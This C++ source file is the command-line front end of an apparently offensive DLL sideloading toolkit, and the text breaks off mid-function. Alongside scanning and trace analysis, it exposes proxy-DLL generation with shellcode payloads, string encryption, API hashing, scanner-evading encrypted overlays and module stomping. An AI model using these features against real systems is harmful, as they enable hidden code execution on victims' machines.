// language: C++, file: src/main.cpp, target: Windows 11, MSVC
// deepwater CLI — commands: info, scan, triage, pair, trace, procmon, dirs,
// known, proxy, build, stomp, convert, craft, test, validate, report,
// selftest, version
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>

#include "pe.hpp"
#include "trust.hpp"
#include "kdll.hpp"
#include "protect.hpp"
#include "scan.hpp"
#include "catalog.hpp"
#include "verdict.hpp"
#include "procmon.hpp"
#include "pml.hpp"
#include "loadscan.hpp"
#include "acl.hpp"
#include "hijack.hpp"
#include "proxy.hpp"
#include "convert.hpp"
#include "craft.hpp"
#include "toolchain.hpp"
#include "workflow.hpp"
#include "validate.hpp"
#include "version.hpp"

#include <algorithm>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <filesystem>
#include <fstream>
#include <sstream>
#include <string>
#include <vector>

namespace {

using namespace deepwater;

void print_usage() {
    std::printf(
        "deepwater — DLL sideloading research platform\n"
        "\n"
        "usage:\n"
        "  deepwater info <file> [--full] [--dataset <dir>]\n"
        "                                   static triage report\n"
        "  deepwater scan <dir> [--full] [--dataset <dir>]\n"
        "                                   sweep a directory: score every PE image\n"
        "                                   with the 50/30/20 model, cross-referenced\n"
        "                                   against the HijackLibs dataset\n"
        "  deepwater trace <trace.csv|.pml> [--full] [--process <name>]\n"
        "                                   classify loader probes from a Procmon-style\n"
        "                                   trace (CSV export or native PML capture): phantom /\n"
        "                                   denied / resolvable / known, plus write access to\n"
        "                                   the probed directories; --process narrows the\n"
        "                                   report to one process's rows\n"
        "  deepwater dirs <dir>...          write access to specific directories\n"
        "  deepwater triage <file> [-o <report.md>] [--dataset <dir>]\n"
        "                                   verdict-first single-file assessment:\n"
        "                                   score/bands/evidence, trust, protections\n"
        "  deepwater pair <file> [--full] [--dataset <dir>]\n"
        "                                   ranked sideload pairs — a host's plantable\n"
        "                                   target DLLs, or a target's documented hosts\n"
        "  deepwater procmon [--out <pml>] [--procmon <path>] [--process <name>]\n"
        "                 [--no-classify] [--] <exe> [args...]\n"
        "                                   live loader trace: start Procmon on a\n"
        "                                   backing file, run the exe, stop, classify\n"
        "                                   (--process narrows to that process)\n"
        "  deepwater test <dll> [--against <target>] [--host <exe>] [--no-load]\n"
        "                                   validate a built artifact: export/ordinal/\n"
        "                                   timestamp parity, version-resource parity,\n"
        "                                   LoadLibrary + GetProcAddress sweep\n"
        "  deepwater validate <host.exe> <proxy.dll> [--no-box] [--keep]\n"
        "                 [--timeout <sec>]\n"
        "                                   end-to-end execution proof: stage the pair\n"
        "                                   in a sandbox, run the host with and without\n"
        "                                   the plant, prove the payload MessageBox fired\n"
        "                                   inside the host, confirm the loaded module\n"
        "                                   path is the planted copy, and require\n"
        "                                   crash-free exit + stdout parity with the\n"
        "                                   proxy-less baseline (--no-box skips the\n"
        "                                   MessageBox proof for payload=none)\n"
        "  deepwater report <file|dir> -o <out.md> [--dataset <dir>]\n"
        "                                   write the Markdown assessment (single file)\n"
        "                                   or directory sweep to a file\n"
        "  deepwater known [name]           KnownDLLs: list, or test one name\n"
        "  deepwater proxy <target.dll> [-o <dir>] [--name <out.dll>]\n"
        "                 [--real <path>] [--payload messagebox|shellcode|custom|pefile|none]\n"
        "                 [--shellcode <file>] [--pe <file>] [--pe-is-dll]\n"
        "                 [--payload-source <file>] [--defer]\n"
        "                 [--no-version] [--no-build-bat]\n"
        "                 [--evasion | --encrypt-strings] [--api-hash]\n"
        "                                   generate a proxy-DLL project: export mirror\n"
        "                                   (.def + MASM jump stubs, ordinals verbatim,\n"
        "                                   mangled/ordinal-only/forwarded handled),\n"
        "                                   DllMain payload, RT_VERSION clone, build.bat;\n"
        "                                   --evasion = encrypted strings + API hashing\n"
        "  deepwater build <dir> [-o <out.dll>] [--tool auto|msvc|mingw]\n"
        "                 [--arch x64|x86] [--no-stomp] [--verbose]\n"
        "                                   one-button compile of a generated project:\n"
        "                                   vswhere -> vcvars env capture -> cl/ml64/link\n"
        "                                   (or g++/windres), then timestamp stomp\n"
        "  deepwater stomp <file> --ts <n>  patch TimeDateStamp (dec or 0x hex)\n"
        "  deepwater convert <exe> -o <out.dll> [--keep-cfg]\n"
        "                                   EXE->DLL: IMAGE_FILE_DLL flag + injected\n"
        "                                   DllMain stub + export directory exposing\n"
        "                                   the original entry as OEP (run it with\n"
        "                                   rundll32 \"out.dll\",OEP); relocations are\n"
        "                                   verified, CFG neutralized, checksum redone\n"
        "  deepwater craft <proxy.dll> <payload> [-o <out.dll>] [--no-deflate]\n"
        "                                   bake an encrypted payload into a built\n"
        "                                   proxy DLL as a post-section PE overlay:\n"
        "                                   ChaCha20 (per-build key) + optional\n"
        "                                   deflate + SHA-256 integrity tag, located\n"
        "                                   at runtime by a 16-byte EOF trailer.\n"
        "                                   The ciphertext lives outside every\n"
        "                                   section, invisible to section-hash\n"
        "                                   scanners; link runtime/dw_loader.c into\n"
        "                                   the proxy's DllMain to decrypt + verify\n"
        "                                   + module-stomp + execute it from\n"
        "                                   signed-module-backed pages\n"
        "  deepwater selftest [file]        parse + sanity checks (default: self)\n"
        "  deepwater version                build identity\n"
        "\n"
        "dataset: data/hijacklibs (run tools/fetch_hijacklibs.ps1 to install);\n"
        "         --dataset overrides, and it is auto-discovered next to the exe.\n");
}

namespace fs = std::filesystem;

// Locate the HijackLibs dataset without being told: try --dataset (caller
// handles), then data/hijacklibs beside the executable, then up to three
// parents (build/Release -> project root), then the working directory.
std::string find_dataset_dir() {
    std::vector<fs::path> roots;
    char mod[MAX_PATH] = {};
    const DWORD n = GetModuleFileNameA(nullptr, mod, MAX_PATH);
    if (n > 0 && n < MAX_PATH) {
        fs::path exe_dir = fs::path(mod).parent_path();
        for (int up = 0; up < 4 && !exe_dir.empty(); ++up) {
            roots.push_back(exe_dir);
            exe_dir = exe_dir.parent_path();
        }
    }
    roots.emplace_back(fs::current_path());

    std::error_code ec;
    for (const fs::path& r : roots) {
        const fs::path cand = r / "data" / "hijacklibs";
        if (fs::is_directory(cand, ec)) return cand.string();
    }
    return std::string();
}

std::string base_name_of(const std::string& s) {
    const size_t slash = s.find_last_of("\\/");
    return slash == std::string::npos ? s : s.substr(slash + 1);
}

std::string lower_copy(std::string s) {
    std::transform(s.begin(), s.end(), s.begin(),
                   [](unsigned char c) { return static_cast<char>(std::tolower(c)); });
    return s;
}

// Dataset wiring for every command that takes --dataset: the option wins,
// else auto-discovery next to the exe, else the command runs without one
// (scores simply lose their cross-reference). store must outlive the use.
const HijackDataset* setup_dataset(const std::string& opt, HijackDataset& store) {
    const std::string dir = !opt.empty() ? opt : find_dataset_dir();
    if (dir.empty()) return nullptr;
    store = load_hijacklibs(dir);
    if (store.ok) return &store;
    if (!opt.empty())
        std::fprintf(stderr, "warning: dataset %s: %s\n", dir.c_str(),
                     store.error.c_str());
    return nullptr;
}

int cmd_info(const std::string& path, bool full, const HijackDataset* dataset) {
    using namespace deepwater;

    // one pipeline: parse -> trust/catalog -> protections -> dynamic -> verdict
    const Assessment a = assess_file(path, dataset);
    if (!a.ok) {
        std::fprintf(stderr, "error: %s: %s\n", path.c_str(), a.error.c_str());
        return 1;
    }
    const PeImage& img = a.img;
    const TrustResult& trust = a.trust;

    std::printf("file          : %s\n", path.c_str());
    std::printf("size          : %zu bytes\n", img.bytes.size());
    std::printf("format        : %s%s\n", img.pe32_plus ? "PE32+" : "PE32",
                img.is_dll ? "  [DLL]" : "  [EXE]");
    std::printf("machine       : %s (0x%04X)\n", machine_str(img.machine), img.machine);
    std::printf("subsystem     : %s (%u)\n", subsystem_str(img.subsystem), img.subsystem);
    std::printf("image base    : %s\n", hex64(img.image_base).c_str());
    std::printf("entry point   : %s\n", hex32(img.entry_rva).c_str());
    std::printf("timestamp     : %s (%s)\n", hex32(img.timestamp).c_str(),
                iso_utc(img.timestamp).c_str());
    std::printf("alignment     : section 0x%X  file 0x%X\n", img.section_alignment,
                img.file_alignment);
    std::printf("relocations   : %s\n", img.relocs_stripped ? "STRIPPED" : "present");

    const ProtectionReport& prot = a.prot;
    std::printf("protections   : %s\n", protection_summary(prot).c_str());
    std::printf("entry section : %s\n", prot.entry_point_in_exec_section ? "executable"
                                                                          : "NON-EXECUTABLE");
    if (prot.load_config_present) {
        std::printf("load config   : size 0x%X  cookie %s  CF functions %llu  SEH table %s\n",
                    prot.load_config_size, hex64(prot.security_cookie).c_str(),
                    static_cast<unsigned long long>(prot.guard_cf_function_count),
                    prot.seh_table_present ? "present" : "absent");
        std::printf("cf guards     : instrumented=%s table=%s export_suppress=%s rf=%s retpoline=%s\n",
                    prot.cfg_instrumented ? "y" : "n", prot.cfg_function_table ? "y" : "n",
                    prot.cfg_export_suppression ? "y" : "n", prot.return_flow_guard ? "y" : "n",
                    prot.retpoline ? "y" : "n");
    } else {
        std::printf("load config   : absent\n");
    }
    if (prot.ex_chars_present) {
        std::printf("ex chars      : 0x%02X  CET=%s CET_STRICT=%s HOTPATCH=%s FWD_CFI=%s\n",
                    prot.ex_chars, prot.cet_compat ? "y" : "n", prot.cet_strict ? "y" : "n",
                    prot.hotpatch_compatible ? "y" : "n", prot.forward_cfi_compat ? "y" : "n");
    } else {
        std::printf("ex chars      : absent (no debug-dir type 20 entry)\n");
    }
    if (!prot.wx_sections.empty()) {
        std::printf("W+X sections : ");
        for (size_t i = 0; i < prot.wx_sections.size(); ++i) {
            std::printf("%s%s", i ? " " : "", prot.wx_sections[i].c_str());
        }
        std::printf("\n");
    } else {
        std::printf("W+X sections : none\n");
    }
    for (const auto& n : prot.notes) std::printf("note          : %s\n", n.c_str());

    // Embedded-signature truth comes from the cert table itself: a file may be
    // catalog-signed (no blob here) and still verify via Get-AuthenticodeSignature.
    const bool blob = a.has_blob;
    const CatalogResult& cat_result = a.catalog;
    const bool trusted = a.trusted;

    if (trust.valid) {
        std::printf("signature     : VALID (embedded)\n");
    } else if (blob) {
        std::printf("signature     : INVALID (embedded blob present, rejected: %s)\n",
                    trust.status_text.c_str());
    } else {
        // No embedded blob: the trust story lives in the catalogs, so ask them.
        std::printf("signature     : ABSENT (no embedded blob)\n");
        if (!cat_result.checked) {
            std::printf("catalog       : not checked (%s)\n", cat_result.error.c_str());
        } else if (!cat_result.member) {
            std::printf("catalog       : no catalog membership — file is UNSIGNED\n");
        } else {
            const size_t slash = cat_result.catalog_path.find_last_of("\\/");
            const std::string base = (slash == std::string::npos)
                ? cat_result.catalog_path : cat_result.catalog_path.substr(slash + 1);
            std::printf("catalog       : %s — %s  [%s, %s]\n", base.c_str(),
                        cat_result.verified ? "VALID" : "INVALID", cat_result.hash_algo.c_str(),
                        cat_result.status_text.c_str());
            if (full) std::printf("catalog path  : %s\n", cat_result.catalog_path.c_str());
        }
    }
    if (blob) {
        std::printf("cert table    : offset %s  size %s\n", hex32(img.security_dir.rva).c_str(),
                    hex32(img.security_dir.size).c_str());
    } else {
        std::printf("cert table    : absent\n");
    }

    if (blob) {
        const SignerDetail& signer = a.signer;
        if (signer.present) {
            std::printf("signer        : %s\n", signer.signer.subject.c_str());
            std::printf("issuer        : %s\n", signer.signer.issuer.c_str());
            std::printf("validity      : %s .. %s (%s)\n", signer.signer.not_before.c_str(),
                        signer.signer.not_after.c_str(),
                        signer.signer.time_valid ? "in window" : "OUT OF WINDOW");
            std::printf("serial        : %s\n", signer.signer.serial_hex.c_str());
            std::printf("sha256        : %s\n", signer.thumbprint_sha256.c_str());
            std::printf("chain         : %zu certs, status %s (0x%08lX)\n", signer.chain.size(),
                        chain_status_text(static_cast<unsigned long>(signer.chain_status)).c_str(),
                        static_cast<unsigned long>(signer.chain_status));
            if (full) {
                for (const auto& subject : signer.chain) {
                    std::printf("                - %s\n", subject.c_str());
                }
            }
        } else {
            std::printf("signer        : unavailable (%s)\n", signer.error.c_str());
        }
    }
    for (const auto& w : img.warnings) std::printf("note          : %s\n", w.c_str());

    std::printf("\nsections (%zu):\n", img.sections.size());
    std::printf("  %-8s  %-10s  %-10s  %-10s  %s\n", "name", "va", "vsize", "raw", "chars");
    for (const auto& s : img.sections) {
        std::printf("  %-8s  %-10s  %-10s  %-10s  %s\n", s.name.c_str(),
                    hex32(s.virtual_address).c_str(), hex32(s.virtual_size).c_str(),
                    hex32(s.raw_size).c_str(), hex32(s.characteristics).c_str());
    }

    size_t total_funcs = 0;
    for (const auto& m : img.imports) total_funcs += m.functions.size();
    std::printf("\nimports (%zu modules, %zu functions):\n", img.imports.size(), total_funcs);
    for (const auto& m : img.imports) {
        std::printf("  %s%s\n", m.dll.c_str(), m.delay ? "  [delay]" : "");
        const size_t cap = full ? m.functions.size() : std::min<size_t>(m.functions.size(), 12);
        for (size_t i = 0; i < cap; ++i) {
            const auto& f = m.functions[i];
            if (f.by_ordinal) std::printf("    ordinal %u\n", f.ordinal);
            else              std::printf("    %s\n", f.name.c_str());
        }
        if (cap < m.functions.size()) {
            std::printf("    ... (+%zu more, --full to show)\n", m.functions.size() - cap);
        }
    }

    std::printf("\nexports (%zu):  module %s  ordinal base %u  functions %u  named %u\n",
                img.exports.size(), img.export_module.empty() ? "?" : img.export_module.c_str(),
                img.export_ordinal_base, img.export_function_count, img.export_name_count);
    const size_t ecap = full ? img.exports.size() : std::min<size_t>(img.exports.size(), 20);
    for (size_t i = 0; i < ecap; ++i) {
        const auto& e = img.exports[i];
        const char* name = e.name.empty() ? "(ordinal)" : e.name.c_str();
        if (e.forwarded) {
            std::printf("  @%-5u  %s  -> %s\n", e.ordinal, name, e.forward.c_str());
        } else {
            std::printf("  @%-5u  %s  %s\n", e.ordinal, name, hex32(e.rva).c_str());
        }
    }
    if (ecap < img.exports.size()) std::printf("  ... (+%zu more)\n", img.exports.size() - ecap);

    // ---- dynamic load surface ----
    const DynamicScan& dyn = a.dyn;
    std::printf("\ndynamic loads: %zu loader APIs imported, %zu string hits, %zu DLL strings, %zu IAT xrefs\n",
                dyn.imported.size(), dyn.string_hits.size(), dyn.dll_strings.size(),
                dyn.callsites.size());
    for (const auto& imp : dyn.imported) std::printf("  import  %s\n", imp.c_str());
    for (const auto& cs : dyn.callsites) {
        std::printf("  xref    %s  %s @ 0x%llX\n", cs.api.c_str(), cs.kind.c_str(),
                    static_cast<unsigned long long>(cs.offset));
    }
    const size_t hcap = full ? dyn.string_hits.size() : std::min<size_t>(dyn.string_hits.size(), 10);
    for (size_t i = 0; i < hcap; ++i) {
        const auto& h = dyn.string_hits[i];
        std::printf("  string  %s%s @ 0x%llX\n", h.text.c_str(), h.wide ? " (utf16)" : "",
                    static_cast<unsigned long long>(h.offset));
    }
    if (hcap < dyn.string_hits.size()) {
        std::printf("  ... (+%zu more string hits, --full to show)\n",
                    dyn.string_hits.size() - hcap);
    }
    const size_t dcap = full ? dyn.dll_strings.size() : std::min<size_t>(dyn.dll_strings.size(), 15);
    for (size_t i = 0; i < dcap; ++i) {
        const auto& h = dyn.dll_strings[i];
        std::printf("  dllstr  %s%s @ 0x%llX\n", h.text.c_str(), h.wide ? " (utf16)" : "",
                    static_cast<unsigned long long>(h.offset));
    }
    if (dcap < dyn.dll_strings.size()) {
        std::printf("  ... (+%zu more DLL strings, --full to show)\n",
                    dyn.dll_strings.size() - dcap);
    }

    // ---- verdict ----
    const std::string fname = base_name_of(path);
    const Verdict& v = a.verdict;
    std::printf("\nverdict       : %s\n", v.summary.c_str());
    std::printf("  role        : %s   file: %s\n", role_str(v.role), fname.c_str());
    std::printf("  trust       : %s\n", trusted ? "holds" : "does NOT hold");
    if (dataset && dataset->ok) {
        if (v.documented_vulns > 0) {
            if (v.role == Role::Target) {
                std::printf("  dataset     : documented (%s) — %zu vulnerable executable(s)\n",
                            v.documented_vendor.empty() ? "no vendor"
                                                        : v.documented_vendor.c_str(),
                            v.documented_vulns);
            } else {
                std::printf("  dataset     : documented (%s) — vulnerable host for %zu DLL entry(ies)\n",
                            v.documented_vendor.empty() ? "no vendor"
                                                        : v.documented_vendor.c_str(),
                            v.documented_vulns);
            }
        } else {
            std::printf("  dataset     : not documented in HijackLibs\n");
        }
    } else {
        std::printf("  dataset     : not loaded (HijackLibs cross-reference unavailable)\n");
    }
    for (const auto& s : v.reasons)   std::printf("  + %s\n", s.c_str());
    for (const auto& s : v.penalties) std::printf("  - %s\n", s.c_str());
    for (const auto& s : v.blockers)  std::printf("  ! %s\n", s.c_str());

    return 0;
}

std::string join_commas(const std::vector<std::string>& v) {
    std::string s;
    for (size_t i = 0; i < v.size(); ++i) {
        if (i) s += ", ";
        s += v[i];
    }
    return s;
}

// ---- scan <dir>: sweep every PE image under dir, score each candidate ----
// (the sweep itself is deepwater::scan_directory in workflow.cpp — one
// implementation shared with the Markdown report; this command only prints)

int cmd_scan(const std::string& dir, bool full, const HijackDataset* dataset) {
    using namespace deepwater;

    // the sweep itself lives in the core (workflow.cpp) so `scan` and the
    // Markdown report share one implementation
    const ScanResult r = scan_directory(dir, dataset);
    if (!r.ok) {
        std::fprintf(stderr, "error: %s: %s\n", dir.c_str(), r.error.c_str());
        return 1;
    }

    std::printf("scan          : %s\n", r.dir.c_str());
    if (dataset && dataset->ok) {
        std::printf("dataset       : %zu entries, %zu vulnerable-exe records (%s)\n",
                    dataset->entries.size(), dataset->vuln_exe_index.size(),
                    dataset->source_hint.empty() ? "loaded" : dataset->source_hint.c_str());
    } else {
        std::printf("dataset       : not loaded — scores lack HijackLibs corroboration\n");
    }
    std::printf("images        : %zu PE files (%zu parsed, %zu not PE), %zu trusted\n",
                r.files_seen, r.rows.size(), r.unparsed, r.trusted);
    std::printf("tiers         : %zu Real, %zu Likely, %zu Theoretical, %zu N-A"
                "   (documented: %zu)\n",
                r.n_real, r.n_likely, r.n_theo, r.n_na, r.n_documented);

    const std::vector<ScanRow>& rows = r.rows;
    if (rows.empty()) {
        std::printf("no PE images found\n");
        return 0;
    }

    const size_t cap = full ? rows.size() : 25;
    std::printf("\n  %5s  %-11s  %-6s  %-13s  %s\n",
                "score", "tier", "role", "E/I/C", "file");
    for (size_t i = 0; i < rows.size() && i < cap; ++i) {
        const ScanRow& row = rows[i];
        char bands[32];
        std::snprintf(bands, sizeof(bands), "%.0f/%.0f/%.0f",
                      row.v.bands.exploitability, row.v.bands.impact, row.v.bands.confidence);
        std::printf("  %5.2f  %-11s  %-6s  %-13s  %s%s%s\n",
                    row.v.score, tier_str(row.v.tier), role_str(row.v.role), bands,
                    row.path.c_str(),
                    row.v.documented_vulns > 0 ? "  [documented]" : "",
                    row.trusted ? "" : "  [unsigned]");
    }
    if (rows.size() > cap) {
        std::printf("  ... (+%zu more, --full)\n", rows.size() - cap);
    }

    if (full) {
        std::printf("\nreasons:\n");
        for (const ScanRow& row : rows) {
            if (row.v.tier != Tier::Real && row.v.tier != Tier::Likely) continue;
            std::printf("  %s (%.2f)\n", row.path.c_str(), row.v.score);
            for (const auto& s : row.v.reasons)   std::printf("    + %s\n", s.c_str());
            for (const auto& s : row.v.penalties) std::printf("    - %s\n", s.c_str());
            for (const auto& s : row.v.blockers)  std::printf("    ! %s\n", s.c_str());
        }
    }
    return 0;
}

// The classification report, shared by `trace` (a file we import) and
// `procmon` (a capture we just made): counts, per-class groups, and the
// ACL view of the directories the loader probed. filter_note, when set,
// describes a process filter the caller applied to the log beforehand.
void print_load_report(const char* label, const std::string& path,
                       const PmLog& log, const LoadReport& rep, bool full,
                       const std::string& filter_note = "") {
    size_t n_phantom = 0, n_denied = 0, n_res = 0, n_known = 0, n_unknown = 0;
    for (const auto& o : rep.loads) {
        switch (o.cls) {
            case LoadClass::Phantom:    ++n_phantom; break;
            case LoadClass::Denied:     ++n_denied; break;
            case LoadClass::Resolvable: ++n_res; break;
            case LoadClass::KnownDll:   ++n_known; break;
            default:                    ++n_unknown; break;
        }
    }

    std::printf("%-14s: %s\n", label, path.c_str());
    if (!filter_note.empty())
        std::printf("filter         : %s\n", filter_note.c_str());
    std::printf("columns       : %zu   rows: %zu read, %zu considered, %zu ignored\n",
                log.columns.size(), log.rows_total, rep.rows_considered, rep.rows_ignored);
    std::printf("loads         : %zu distinct images — %zu phantom, %zu denied, %zu resolvable, "
                "%zu known, %zu unknown\n",
                rep.loads.size(), n_phantom, n_denied, n_res, n_known, n_unknown);

    auto group = [&](LoadClass cls, const char* title, size_t cap) {
        size_t total = 0;
        for (const auto& o : rep.loads) {
            if (o.cls == cls) ++total;
        }
        if (total == 0) {
            std::printf("\n%s: none\n", title);
            return;
        }
        std::printf("\n%s (%zu):\n", title, total);
        size_t shown = 0;
        for (const auto& o : rep.loads) {
            if (o.cls != cls) continue;
            if (shown >= cap && !full) {
                std::printf("  ... (+%zu more, --full)\n", total - shown);
                return;
            }
            std::printf("  %-34s %3zu probes  %s\n", o.dll.c_str(), o.events,
                        o.first_path.c_str());
            if (!o.processes.empty()) {
                std::printf("      by: %s\n", join_commas(o.processes).c_str());
            }
            ++shown;
        }
    };

    group(LoadClass::Phantom, "phantom (referenced, never found — plantable)", 40);
    group(LoadClass::Denied, "denied (present but unopenable)", 20);
    group(LoadClass::Resolvable, "resolvable (found on disk)", full ? static_cast<size_t>(-1) : 5);
    group(LoadClass::KnownDll, "known (loader short-circuits search)",
          full ? static_cast<size_t>(-1) : 10);

    // ---- who may write into the directories the loader probed? ----
    std::vector<std::string> dirs;
    for (const auto& o : rep.loads) {
        if (o.cls != LoadClass::Phantom && o.cls != LoadClass::Denied) continue;
        if (o.dir.empty()) continue;
        dirs.push_back(o.dir);
    }
    if (!dirs.empty()) {
        std::printf("\nsearch-path ACLs:\n");
        for (const auto& d : check_directories(dirs)) {
            std::printf("  %-40s me=%s std=%s everyone=%s  %s\n", d.dir.c_str(),
                        d.writable_by_me ? "WRITE" : "-",
                        d.writable_by_users ? "WRITE" : "-",
                        d.writable_by_everyone ? "WRITE" : "-",
                        d.detail.c_str());
        }
    }
}

// case-insensitive process match: "where" also matches "where.exe"
bool process_match(const std::string& row_process, const std::string& want) {
    const std::string a = lower_copy(row_process), b = lower_copy(want);
    if (a == b) return true;
    if (b.find('.') == std::string::npos) return a == b + ".exe";
    return false;
}

// Keep only one process's rows BEFORE classification, so the whole report
// (counts, groups, ACLs) reflects that process alone. Returns rows kept;
// when 0, *names collects the processes the trace does contain (for the
// error message).
size_t filter_log_to_process(PmLog& log, const std::string& want,
                             std::vector<std::string>* names = nullptr) {
    std::vector<PmEvent> out;
    out.reserve(log.events.size());
    for (const auto& e : log.events) {
        if (process_match(e.process, want)) out.push_back(e);
    }
    if (out.empty() && names != nullptr) {
        std::vector<std::string> seen;
        for (const auto& e : log.events) {
            if (std::find(seen.begin(), seen.end(), e.process) == seen.end())
                seen.push_back(e.process);
        }
        std::sort(seen.begin(), seen.end());
        *names = std::move(seen);
    }
    const size_t kept = out.size();
    log.events.swap(out);
    log.rows_total = log.events.size();
    return kept;
}

int cmd_trace(int argc, char** argv) {
    using namespace deepwater;

    if (argc < 3) { print_usage(); return 2; }
    const std::string csv_path = argv[2];
    bool full = false;
    std::string process;
    for (int i = 3; i < argc; ++i) {
        if (std::strcmp(argv[i], "--full") == 0) full = true;
        else if (std::strcmp(argv[i], "--process") == 0 && i + 1 < argc)
            process = argv[++i];
        else {
            std::fprintf(stderr, "error: unknown argument '%s'\n", argv[i]);
            return 2;
        }
    }

    // Auto-detect: native PML capture (PML_ magic) vs Procmon CSV export.
    PmLog log = is_pml_file(csv_path) ? load_procmon_pml(csv_path)
                                      : parse_procmon_csv_file(csv_path);
    if (!log.ok) {
        std::fprintf(stderr, "error: %s: %s\n", csv_path.c_str(), log.error.c_str());
        return 1;
    }

    std::string filter_note;
    if (!process.empty()) {
        const size_t total_before = log.rows_total;
        std::vector<std::string> names;
        const size_t kept = filter_log_to_process(log, process, &names);
        if (kept == 0) {
            std::fprintf(stderr, "error: no rows for process '%s' in %s\n",
                         process.c_str(), csv_path.c_str());
            std::fprintf(stderr, "processes in the trace:");
            for (size_t i = 0; i < names.size() && i < 15; ++i)
                std::fprintf(stderr, " %s", names[i].c_str());
            if (names.size() > 15) std::fprintf(stderr, " ...");
            std::fprintf(stderr, "\n");
            return 1;
        }
        filter_note = process + " (" + std::to_string(kept) + " of " +
                      std::to_string(total_before) + " rows)";
    }

    const KnownDllSet known = load_known_dlls();
    const LoadReport rep = classify_loads(log, known);
    if (!rep.ok) {
        std::fprintf(stderr, "error: %s: %s\n", csv_path.c_str(), rep.error.c_str());
        return 1;
    }

    print_load_report("trace", csv_path, log, rep, full, filter_note);
    return 0;
}

int cmd_dirs(const std::vector<std::string>& dirs) {
    using namespace deepwater;
    const auto perms = check_directories(dirs);
    if (perms.empty()) {
        std::fprintf(stderr, "error: no directories given\n");
        return 2;
    }
    for (const auto& d : perms) {
        std::printf("%-40s %s\n", d.dir.c_str(),
                    d.exists ? "" : "(missing)");
        std::printf("    me=%s standard-users=%s everyone=%s deny_user_ace=%s\n",
                    d.writable_by_me ? "WRITE" : "-",
                    d.writable_by_users ? "WRITE" : "-",
                    d.writable_by_everyone ? "WRITE" : "-",
                    d.deny_ace_for_users ? "yes" : "no");
        if (d.writable_by_users) std::printf("    granted by: %s\n", d.writable_by_group.c_str());
        std::printf("    %s\n", d.detail.c_str());
    }
    return 0;
}

// ---- Phase 4: proxy-DLL project generation ----

void read_file_bytes(const std::string& path, std::vector<uint8_t>& out,
                     std::string& err) {
    std::ifstream f(path, std::ios::binary);
    if (!f) { err = "cannot read " + path; return; }
    out.assign(std::istreambuf_iterator<char>(f), std::istreambuf_iterator<char>());
    if (out.empty()) err = "file is empty: " + path;
}

int cmd_proxy(int argc, char** argv) {
    using namespace deepwater;
    if (argc < 3) { print_usage(); return 2; }
    const std::string target = argv[2];

    ProxyOptions opts;
    std::string shellcode_path, source_path, pe_path;
    bool payload_flag = false;
    for (int i = 3; i < argc; ++i) {
        const std::string a = argv[i];
        auto need = [&](const char* flag) -> const char* {
            if (i + 1 >= argc) {
                std::fprintf(stderr, "error: %s needs a value\n", flag);
                return nullptr;
            }
            return argv[++i];
        };
        if (a == "-o" || a == "--out") {
            const char* v = need(a.c_str()); if (!v) return 2;
            opts.out_dir = v;
        } else if (a == "--name") {
            const char* v = need(a.c_str()); if (!v) return 2;
            opts.out_name = v;
        } else if (a == "--real") {
            const char* v = need(a.c_str()); if (!v) return 2;
            opts.real_path = v;
        } else if (a == "--payload") {
            const char* v = need(a.c_str()); if (!v) return 2;
            payload_flag = true;
            const std::string k = v;
            if      (k == "messagebox") opts.payload = PayloadKind::MessageBox;
            else if (k == "shellcode")  opts.payload = PayloadKind::Shellcode;
            else if (k == "custom")     opts.payload = PayloadKind::Custom;
            else if (k == "pefile")     opts.payload = PayloadKind::PeFile;
            else if (k == "none")       opts.payload = PayloadKind::None;
            else {
                std::fprintf(stderr, "error: unknown --payload '%s'\n", v);
                return 2;
            }
        } else if (a == "--shellcode") {
            const char* v = need(a.c_str()); if (!v) return 2;
            shellcode_path = v;
        } else if (a == "--pe") {
            const char* v = need(a.c_str()); if (!v) return 2;
            pe_path = v;
        } else if (a == "--pe-is-dll") {
            opts.pe_is_dll = true;
        } else if (a == "--payload-source") {
            const char* v = need(a.c_str()); if (!v) return 2;
            source_path = v;
        } else if (a == "--defer") {
            opts.defer = true;
        } else if (a == "--no-version") {
            opts.clone_version = false;
        } else if (a == "--no-build-bat") {
            opts.emit_build_bat = false;
        } else if (a == "--evasion") {
            opts.encrypt_strings = true;
            opts.api_hash = true;
        } else if (a == "--encrypt-strings") {
            opts.encrypt_strings = true;
        } else if (a == "--api-hash") {
            opts.api_hash = true;
        } else {
            std::fprintf(stderr, "error: unknown flag '%s'\n", a.c_str());
            return 2;
        }
    }

    // defaults: ./proxy_<stem>, target basename as output name
    const std::string base = base_name_of(target);
    if (opts.out_name.empty()) opts.out_name = base;
    if (opts.out_dir.empty()) {
        opts.out_dir = (fs::current_path() / ("proxy_" + fs::path(base).stem().string())).string();
    }

    // never write the proxy into the target's own directory: output would
    // shadow (or overwrite) the original
    {
        std::error_code ec1, ec2;
        const fs::path tdir = fs::absolute(fs::path(target).parent_path(), ec1).lexically_normal();
        const fs::path odir = fs::absolute(fs::path(opts.out_dir), ec2).lexically_normal();
        if (!ec1 && !ec2 && _stricmp(tdir.string().c_str(), odir.string().c_str()) == 0) {
            std::fprintf(stderr,
                         "error: output directory is the target's own directory "
                         "(would overwrite %s)\n", base.c_str());
            return 2;
        }
    }

    // payload inputs
    if (!shellcode_path.empty() || !source_path.empty()) {
        if (!payload_flag) {
            std::fprintf(stderr, "warning: --shellcode/--payload-source ignored "
                                 "(no --payload given)\n");
        }
    }
    if (opts.payload == PayloadKind::Shellcode) {
        if (shellcode_path.empty()) {
            std::fprintf(stderr, "error: --payload shellcode needs --shellcode <file>\n");
            return 2;
        }
        std::string err;
        read_file_bytes(shellcode_path, opts.shellcode, err);
        if (!err.empty()) { std::fprintf(stderr, "error: %s\n", err.c_str()); return 2; }
    }
    if (opts.payload == PayloadKind::Custom) {
        if (source_path.empty()) {
            std::fprintf(stderr, "error: --payload custom needs --payload-source <file>\n");
            return 2;
        }
        std::vector<uint8_t> raw;
        std::string err;
        read_file_bytes(source_path, raw, err);
        if (!err.empty()) { std::fprintf(stderr, "error: %s\n", err.c_str()); return 2; }
        opts.payload_source.assign(raw.begin(), raw.end());
    }
    if (opts.payload == PayloadKind::PeFile) {
        if (pe_path.empty()) {
            std::fprintf(stderr, "error: --payload pefile needs --pe <file>\n");
            return 2;
        }
        std::string err;
        read_file_bytes(pe_path, opts.pe_payload, err);
        if (!err.empty()) { std::fprintf(stderr, "error: %s\n", err.c_str()); return 2; }
    }

    PeImage img = parse_pe_file(target);
    if (!img.valid) {
        std::fprintf(stderr, "error: %s: %s\n", target.c_str(), img.error.c_str());
        return 1;
    }
    if (!img.is_dll) {
